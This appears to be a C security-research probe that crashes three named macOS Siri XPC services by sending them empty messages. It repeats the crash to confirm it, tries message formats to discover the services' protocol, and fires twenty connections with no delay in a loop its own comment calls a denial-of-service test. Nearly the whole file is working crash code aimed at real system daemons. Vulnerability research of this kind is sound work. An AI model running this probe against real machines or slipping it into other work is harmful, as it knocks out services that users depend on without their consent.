/*
 * siri_crash_probe.c — Targeted probe of Siri services that crash on empty XPC
 * Tests: repeated crash triggering, message format discovery, crash resilience
 * Authorized security research tool.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <xpc/xpc.h>
#include <dispatch/dispatch.h>

typedef enum { INVALID, INTERRUPTED, REPLY, ERR_OTHER } result_t;

static result_t send_and_check(xpc_connection_t conn, xpc_object_t msg) {
    xpc_object_t reply = xpc_connection_send_message_with_reply_sync(conn, msg);
    if (!reply) return ERR_OTHER;
    if (reply == XPC_ERROR_CONNECTION_INVALID) return INVALID;
    if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) return INTERRUPTED;
    if (xpc_get_type(reply) == XPC_TYPE_ERROR) return ERR_OTHER;
    printf("    GOT REPLY: %s\n", xpc_copy_description(reply));
    return REPLY;
}

static const char *result_name(result_t r) {
    switch (r) {
        case INTERRUPTED: return "CRASHED";
        case INVALID: return "INVALID";
        case REPLY: return "REPLY";
        default: return "OTHER";
    }
}

static void probe_crasher(const char *name) {
    printf("\n=== Probing crasher: %s ===\n", name);

    /* Test 1: Repeated empty dict — does it crash every time? */
    printf("  Test 1: Repeated empty dict (5 tries, 2s apart)...\n");
    int crashes = 0;
    for (int i = 0; i < 5; i++) {
        xpc_connection_t conn = xpc_connection_create_mach_service(name, NULL, 0);
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
        xpc_connection_resume(conn);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        result_t r = send_and_check(conn, msg);
        printf("    try %d: %s\n", i, result_name(r));
        if (r == INTERRUPTED) crashes++;
        xpc_release(msg);
        xpc_connection_cancel(conn);
        usleep(2000000);
    }
    printf("  Crashes: %d/5\n", crashes);

    if (crashes == 0) return;

    /* Test 2: Various message formats */
    printf("  Test 2: Message format discovery...\n");

    struct { const char *desc; int type; const char *key; const char *sval; int64_t ival; } tests[] = {
        {"version=1",       1, "version", NULL, 1},
        {"op=ping",         0, "op", "ping", 0},
        {"type=0",          1, "type", NULL, 0},
        {"command=ping",    0, "command", "ping", 0},
        {"message=hello",   0, "message", "hello", 0},
        {"action=query",    0, "action", "query", 0},
        {"interface=1",     1, "interface", NULL, 1},
        {"selector=ping",   0, "selector", "ping", 0},
        {NULL, 0, NULL, NULL, 0}
    };

    for (int i = 0; tests[i].desc; i++) {
        usleep(1500000);
        xpc_connection_t conn = xpc_connection_create_mach_service(name, NULL, 0);
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
        xpc_connection_resume(conn);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        if (tests[i].type == 0)
            xpc_dictionary_set_string(msg, tests[i].key, tests[i].sval);
        else
            xpc_dictionary_set_int64(msg, tests[i].key, tests[i].ival);

        result_t r = send_and_check(conn, msg);
        printf("    %s: %s\n", tests[i].desc, result_name(r));
        xpc_release(msg);
        xpc_connection_cancel(conn);
    }

    /* Test 3: Rapid-fire crash (DoS potential) */
    printf("  Test 3: Rapid-fire crash test (20 connections, no delay)...\n");
    int rapid_crashes = 0;
    for (int i = 0; i < 20; i++) {
        xpc_connection_t conn = xpc_connection_create_mach_service(name, NULL, 0);
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
        xpc_connection_resume(conn);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        result_t r = send_and_check(conn, msg);
        if (r == INTERRUPTED) rapid_crashes++;
        xpc_release(msg);
        xpc_connection_cancel(conn);
    }
    printf("  Rapid crashes: %d/20\n", rapid_crashes);
}

int main(void) {
    printf("=== Siri Service Crash Probe ===\n");
    printf("Platform: MacBook Air M5 (T8142)\n");

    const char *crashers[] = {
        "com.apple.siriinferenced",
        "com.apple.siri.context.service",
        "com.apple.siriknowledged",
        NULL
    };

    for (int i = 0; crashers[i]; i++) {
        probe_crasher(crashers[i]);
    }

    printf("\n=== Done ===\n");
    return 0;
}
